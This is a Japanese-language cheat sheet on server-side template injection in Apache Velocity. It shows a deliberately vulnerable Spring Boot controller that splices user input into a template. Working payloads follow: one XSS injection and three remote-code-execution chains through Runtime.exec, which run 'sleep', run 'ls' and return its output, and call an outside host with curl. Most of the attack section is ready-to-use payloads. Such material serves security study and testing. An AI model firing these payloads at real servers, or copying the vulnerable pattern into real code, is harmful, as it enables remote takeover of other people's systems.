# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（Java Velocity)

### SpringBootServer.java

```
import java.io.StringReader;
import java.io.StringWriter;
import org.springframework.boot.*;
import org.springframework.boot.autoconfigure.*;
import org.springframework.stereotype.*;
import org.springframework.web.bind.annotation.*;


import org.apache.velocity.VelocityContext;
import org.apache.velocity.Template;
import org.apache.velocity.app.Velocity;
import org.apache.velocity.app.VelocityEngine;
import org.apache.velocity.runtime.RuntimeServices;
import org.apache.velocity.runtime.RuntimeSingleton;
import org.apache.velocity.runtime.parser.ParseException;
import org.apache.velocity.runtime.parser.node.SimpleNode;

@Controller
@EnableAutoConfiguration
public class SpringBootServer {
	
	

    @RequestMapping("/")
    @ResponseBody
    String home(@RequestParam(required=false,name = "name") String name) {
    	System.out.println(name);
    	if (name == null) {
    		name = "";
    	}
    	
    	String template ="<!DOCTYPE html><html><body>"+
    					"<form action='/' method='post'>"+
    					"First name:<br>"+
    					"<input type='text' name='name' value=''>"+
    					"<input type='submit' value='Submit'>"+
    					"</form><h2>Hello "+
    					name+
    					"</h2></body></html>";
    	
    	RuntimeServices runtimeServices = RuntimeSingleton.getRuntimeServices();
    	StringReader reader = new StringReader(template);
    	
    	Template t = new Template();
    	t.setRuntimeServices(runtimeServices);
    	try {
    		
			t.setData(runtimeServices.parse(reader, "home"));
			t.initDocument();
			VelocityContext context = new VelocityContext();
		    context.put("name", "World");
		    // now render the template into a StringWriter 
		    StringWriter writer = new StringWriter();
		    t.merge( context, writer );
		    template = writer.toString() ;
		    
		} catch (ParseException e) {
			// TODO Return error or something else different from the template
			e.printStackTrace();
		}

    	
    	//dependent of the template engine
    	//https://freemarker.apache.org/docs/api/freemarker/cache/StringTemplateLoader.html
    	/*try {
			Template t = new Template("home", new StringReader(template), new Configuration());
			Writer out = new StringWriter();
	    	try {
				t.process(new HashMap<Object, Object>(),out);
			} catch (TemplateException e) {
				// TODO Auto-generated catch block
				e.printStackTrace();
			}

	    	template = out.toString();
		} catch (IOException e) {
			
			e.printStackTrace();
		}*/
 	
        return template;
    }

    public static void main(String[] args) throws Exception {
    	System.getProperties().put( "server.port", 5052 );
        SpringApplication.run(SpringBootServer.class, args);
    }
}

```

- https://github.com/DiogoMRSilva/websitesVulnerableToSSTI/tree/master/java/Velocity

## 攻撃する方法

### XSS

`#set($xss = '<script>alert(1);</script>') $xss`

### RCE
`#set($s="")#set($stringClass=$s.getClass())#set($runtime=$stringClass.forName("java.lang.Runtime").getRuntime())#set($process=$runtime.exec("sleep 10"))#set($null=$process.waitFor())`

`#set($s="")#set($stringClass=$s.getClass())#set($runtime=$stringClass.forName("java.lang.Runtime").getRuntime())#set($process=$runtime.exec("curl http://bogus.jp/access.php?rce"))#set($null=$process.waitFor())`

`#set($s="")#set($stringClass=$s.getClass())#set($stringBuilderClass=$stringClass.forName("java.lang.StringBuilder"))#set($inputStreamClass=$stringClass.forName("java.io.InputStream"))#set($readerClass=$stringClass.forName("java.io.Reader"))#set($inputStreamReaderClass=$stringClass.forName("java.io.InputStreamReader"))#set($bufferedReaderClass=$stringClass.forName("java.io.BufferedReader"))#set($collectorsClass=$stringClass.forName("java.util.stream.Collectors"))#set($systemClass=$stringClass.forName("java.lang.System"))#set($stringBuilderConstructor=$stringBuilderClass.getConstructor())#set($inputStreamReaderConstructor=$inputStreamReaderClass.getConstructor($inputStreamClass))#set($bufferedReaderConstructor=$bufferedReaderClass.getConstructor($readerClass))#set($runtime=$stringClass.forName("java.lang.Runtime").getRuntime())#set($process=$runtime.exec("ls"))#set($null=$process.waitFor())#set($inputStream=$process.getInputStream())#set($inputStreamReader=$inputStreamReaderConstructor.newInstance($inputStream))#set($bufferedReader=$bufferedReaderConstructor.newInstance($inputStreamReader))#set($stringBuilder=$stringBuilderConstructor.newInstance())#set($output=$bufferedReader.lines().collect($collectorsClass.joining($systemClass.lineSeparator())))$output`

## 参考

https://antgarsil.github.io/posts/velocity/
